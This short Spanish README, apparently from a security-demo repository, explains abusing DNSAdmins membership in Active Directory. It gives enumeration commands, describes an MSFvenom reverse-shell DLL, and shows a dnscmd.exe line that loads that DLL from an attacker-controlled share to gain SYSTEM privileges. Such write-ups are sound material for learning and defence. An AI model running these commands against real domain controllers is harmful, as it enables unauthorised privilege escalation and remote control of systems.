## ¿Qué es LOTL? 
Living off the Land es una técnica que consiste en aprovechar herramientas y funcionalidades legítimas del propio sistema operativo para ejecutar acciones ofensivas sin depender de herramientas externas.

En este repositorio demostraré cómo el abuso de privilegios DNSAdmins en Active Directory puede permitir la modificación de la configuración del servicio DNS y facilitar técnicas como DLL Hijacking.

## ¿Qué necesita un atacante para lograrlo?

Esta técnica pertenece a la fase de post-explotación, por lo que el atacante debe haber obtenido previamente acceso a la infraestructura y contar con credenciales de un usuario que pertenezca al grupo DNSAdmins en Active Directory (pero solo con el acceso, se pueden hacer muchas cosas) :) .

## Enumeracion y Descubrimiento del Permiso 
Una vez obtenido acceso a la infraestructura, nos toca enumerar, para darnos cuenta de que alcance tenemos y hasta donde podemos vulnerar la infraestructura. 

Enumerar la lista de grupos, incluyendo grupos locales:

```cmd
net localgroup , net group
```
Aqui estaremos viendo los grupos de dominio y los grupos locales a los que el usuario forma parte. 

```cmd
DnsAdmins
```
## Ejecución 

Luego de completar el proceso de enumeración, crearé una DLL utilizando ```MSFvenom```, configurada para establecer una conexión reversa hacia mi máquina atacante. La intención es aprovechar que el servicio DNS se ejecuta bajo la cuenta ```NT AUTHORITY\SYSTEM``` de modo que al cargar la DLL, la ejecución herede los privilegios de dicha cuenta.

Living of the Land: 

```cmd
dnscmd.exe /config /serverlevelplugindll \\ip-de-mi-attackermachine\share\raynex.dll (dll maliciosa) 
```
